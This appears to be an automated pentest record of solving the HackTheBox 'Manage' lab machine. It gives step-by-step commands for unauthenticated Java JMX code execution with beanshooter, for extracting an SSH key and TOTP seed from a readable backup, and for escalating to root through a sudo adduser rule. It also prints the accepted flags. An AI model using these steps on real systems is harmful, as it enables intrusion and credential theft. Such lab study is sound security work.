# Manage (HTB machine 687)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T12:42:38Z, IP `10.129.234.57`
- **ArTeX task** 35
- **User flag** `a86d44c7243b65a9171cf7da3e0bc279` — accepted
- **Root flag** `b3645b7e6db6d5276ad33f0c75b8dc34` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 150 blobs referencing `10.129.234.57`.
- ArTeX task `35`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — The Java RMI/JMX endpoint on tcp/2222 accepts unauthenticated connections; beanshooter abused it (StandardMBean/TemplateImpl payload) to execute arbitrary … (finding #66, `Unauthenticated Java RMI/JMX Remote Code Execution`)
  - **high** — useradmin's sudoers rule allows '/usr/sbin/adduser' with a single alphanumeric argument; creating a local user named 'admin' grants that account full sudo (a … (finding #67, `OS Command Privilege Escalation (sudo misconfiguration)`)
  - **medium** — /home/useradmin/backups/backup.tar.gz is world-readable (rw-rw-r-- in a 775 dir); it contains useradmin's SSH ed25519 private key and the .google_authenticator … (finding #68, `Sensitive Data Exposure (exposed backup of SSH key and TOTP secret)`)

## Evidence-backed expansion

### Enumeration

- Asset: Detail (finding #66)
- Host: 10.129.234.57 (HTB "Manage") (finding #66)
- Vulnerable interface: tcp/2222 — Java RMI/JMX remote MBeanServer, bind name jmxrmi (internal endpoint 127.0.1.1:45135); nmap mis-fingerprints the port as EtherNetIP-1 (finding #66)
- Related service: tcp/8080 — Apache Tomcat 10.1.19 (http-nio-8080), Manager/Host-Manager webapps present (finding #66)
- Affected principals: manager, admin (Tomcat UserDatabase / MemoryUserDatabaseMBean) — credentials disclosed; OS account tomcat (uid/gid 1001) — command execution (finding #66)
- Vulnerable component: Unauthenticated JMX remote connector; deployable MBean classes (StandardMBean/TemplateImpl, TonkaBean) (finding #66)
- Asset: manage / 10.129.234.57 (Linux, HackTheBox Easy box), local privilege-escalation surface. (finding #67)
- Vulnerable policy: sudoers rule for user useradmin — (ALL : ALL) NOPASSWD: <redacted> ^[a-zA-Z0-9]+$. (finding #67)
- Enabling condition: a pre-existing sudoers privilege assigned to the username admin (exact line not directly read; proven functionally). (finding #67)
- Interfaces involved for the foothold: SSH on tcp/22 (key + TOTP), RMI/JMX on tcp/2222 (initial access, finding #66). (finding #67)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #66 (critical, `Unauthenticated Java RMI/JMX Remote Code Execution`) — The Java RMI/JMX endpoint on tcp/2222 accepts unauthenticated connections; beanshooter abused it (StandardMBean/TemplateImpl payload) to execute arbitrary commands as the 'tomcat' …**
- **Attack path:** TCP port 2222 on 10.129.234.57 exposes a Java RMI/JMX (JMX Remote API) endpoint (bound name jmxrmi) that accepts connections with no authentication and no TLS. Because the remote MBeanServer is unauthenticated, an unprivileged network attacker can deploy arbitrary MBeans on it; using beanshooter's StandardMBean + TemplateImpl payload the tester executed OS commands as the Tomcat service account tomcat (uid 1001) and dumped the Tomcat MemoryUserDatabase user/password list in cleartext.
- **Reproduction / commands:** (1) Confirm the port is open and it really is a JMX connector: nc -zv -w3 10.129.234.57 2222 and nmap -sT -p2222 10.129.234.57. (2) Fetch the tool (version used in this test): curl -sSL https://github.com/qtc-de/beanshooter/releases/download/v4.1.0/beanshooter-4.1.0-jar-with-dependencies.jar -o beanshooter.jar (3) Enumerate the endpoint for missing authentication and MBean surface: java -jar beanshooter.jar enum 10.129.234.57 2222 Expect: bound name jmxrmi, "does not require authentication", "Vulnerability Status: Vulnerable", 162 MBeans. (4) Dump the Tomcat MemoryUserDatabase (no credentials needed to reach the MBean server): java -jar beanshooter.jar tomcat dump 10.129.234.57 2222 users.txt pass.txt Expect users.txt = manager, admin and two cleartext passwords.

**Finding #67 (high, `OS Command Privilege Escalation (sudo misconfiguration)`) — useradmin's sudoers rule allows '/usr/sbin/adduser' with a single alphanumeric argument; creating a local user named 'admin' grants that account full sudo (a pre-existing sudoers …**
- **Attack path:** On the HTB host manage (10.129.234.57), the useradmin account (uid 1002) is granted a NOPASSWD sudo rule for /usr/sbin/adduser restricted to a single alphanumeric argument: (ALL : ALL) NOPASSWD: <redacted> ^[a-zA-Z0-9]+$. Because the box also carries a sudoers entry for the literal username admin, useradmin can use that restricted rule to create a local user named admin, set its password, log in as it, and obtain full root privileges — root.txt was read end-to-end.
- **Reproduction / commands:** (1) Obtain useradmin SSH credentials from the unauthenticated JMX RCE (finding #66 / node 483): the tomcat service can read /home/useradmin/backups/backup.tar.gz, which contains ~/.ssh/id_ed25519 (private key) and ~/.google_authenticator (base32 TOTP secret … (2) Enumerate the delegation: sudo -n -l → User useradmin may run the following commands on manage: (ALL : ALL) NOPASSWD: <redacted> ^[a-zA-Z0-9]+$ (3) Create the admin account with the restricted command (no sudo password needed): sudo -n /usr/sbin/adduser admin → prompts for a new password; set e.g. <password omitted>, accept defaults for GECOS fields, answer y to "Is the information correct?". (4) Verify the account and that it is not in the sudo group: id admin → uid=1003(admin) gid=1003(admin) groups=1003(admin); getent group sudo → sudo:x:27:karl.

**Finding #68 (medium, `Sensitive Data Exposure (exposed backup of SSH key and TOTP secret)`) — /home/useradmin/backups/backup.tar.gz is world-readable (rw-rw-r-- in a 775 dir); it contains useradmin's SSH ed25519 private key and the .google_authenticator TOTP secret …**
- **Attack path:** On 10.129.234.57 ("Manage"), the home directory of useradmin contains a backup archive that is readable by other local accounts: /home/useradmin/backups/backup.tar.gz is -rw-rw-r-- inside a drwxrwxr-x directory. The archive holds useradmin's OpenSSH ed25519 private key and the plaintext .google_authenticator TOTP seed, so any process running as a different user (here the tomcat service account, uid 1001) can copy it and obtain a full SSH login as useradmin (publickey + TOTP).
- **Reproduction / commands:** (1) Confirm the archive's permissions and readability as tomcat: java -jar beanshooter.jar tonka exec 10.129.234.57 2222 "ls -laR /home/useradmin" Expected: /home/useradmin/backups: -rw-rw-r-- 1 useradmin useradmin 3088 ... backup.tar.gz, and the live .ssh/id_ed25519 shows … (2) Download the archive into the working directory: java -jar beanshooter.jar tonka download 10.129.234.57 2222 /home/useradmin/backups/backup.tar.gz ./backup.tar.gz Expected: [+] 3088 bytes were written to .../backup.tar.gz. (3) List and extract the archive: tar tzf backup.tar.gz → ./.ssh/id_ed25519, ./.ssh/authorized_keys, ./.google_authenticator mkdir -p bk && tar xzf backup.tar.gz -C bk (4) Read both factors: cat bk/.ssh/id_ed25519 (the OpenSSH private key) and cat bk/.google_authenticator (TOTP seed on the first line, followed by rate-limit/reuse directives and the last-used codes).

### Privilege escalation

- **Finding #66 (critical) — The Java RMI/JMX endpoint on tcp/2222 accepts unauthenticated connections; beanshooter abused it (StandardMBean/TemplateImpl payload) to execute …:** TCP port 2222 on 10.129.234.57 exposes a Java RMI/JMX (JMX Remote API) endpoint (bound name jmxrmi) that accepts connections with no authentication and no TLS. Because the remote MBeanServer is unauthenticated, an unprivileged network attacker can deploy arbitrary MBeans on it; using beanshooter's StandardMBean + TemplateImpl payload the tester executed OS commands as the Tomcat service account tomcat (uid 1001) and dumped the Tomcat MemoryUserDatabase user/password list in …
- **Finding #67 (high) — useradmin's sudoers rule allows '/usr/sbin/adduser' with a single alphanumeric argument; creating a local user named 'admin' grants that account full …:** On the HTB host manage (10.129.234.57), the useradmin account (uid 1002) is granted a NOPASSWD sudo rule for /usr/sbin/adduser restricted to a single alphanumeric argument: (ALL : ALL) NOPASSWD: <redacted> ^[a-zA-Z0-9]+$. Because the box also carries a sudoers entry for the literal username admin, useradmin can use that restricted rule to create a local user named admin, set its password, log in as it, and obtain full root privileges — root.txt was read end-to-end.
- **Finding #68 (medium) — /home/useradmin/backups/backup.tar.gz is world-readable (rw-rw-r-- in a 775 dir); it contains useradmin's SSH ed25519 private key and the …:** On 10.129.234.57 ("Manage"), the home directory of useradmin contains a backup archive that is readable by other local accounts: /home/useradmin/backups/backup.tar.gz is -rw-rw-r-- inside a drwxrwxr-x directory. The archive holds useradmin's OpenSSH ed25519 private key and the plaintext .google_authenticator TOTP seed, so any process running as a different user (here the tomcat service account, uid 1001) can copy it and obtain a full SSH login as useradmin (publickey + TOTP).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 687).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=35` has status `done`, completed `2026-11-26T12:55:09.690394+00:00`.
- Findings recorded for this task: 3 (finding IDs #66, #67, #68).
- Measured impact recorded in finding reports: #66: Reachability: 1/1 — nc -zv 10.129.234.57 2222 succeeded; nmap -sT -p2222 reported 2222/tcp open. Authentication bypass: <redacted> — beanshooter enum reported "Remote MBean server does not require authentication / Vulnerability Status: Vulnerable" with zero credentials supplied. … | #67: Root shell obtained and root flag read: 1 of 1 attempts succeeded — sudo -S sh -c '... cat /root/root.txt' returned <hex omitted> in the same session that created the account. Exactly 1 account created (admin, uid/gid 1003) via the restricted command; the argument filter …

### Source references

- Queue entry: `notes/queue.json` (id 687, slug `manage-687`, state `solved`, retired `true`).
- Task record: `data/tasks/35/` (25 files; task name `HTB Manage (10.129.234.57)`).
- Local ARTEX task DB findings: #66, #67, #68.
- Captured transcripts: `data/transcripts/conv-67.jsonl`, `data/transcripts/conv-68.jsonl`, `data/transcripts/conv-69.jsonl`, `data/transcripts/exp35-planner.jsonl`, `data/transcripts/exp35-worker-i478.jsonl`, `data/transcripts/exp35-worker-i486.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 150 blobs referencing `10.129.234.57`.
- Historical ARTEX run log: `.work/logs/box-687.log` (main checkout).
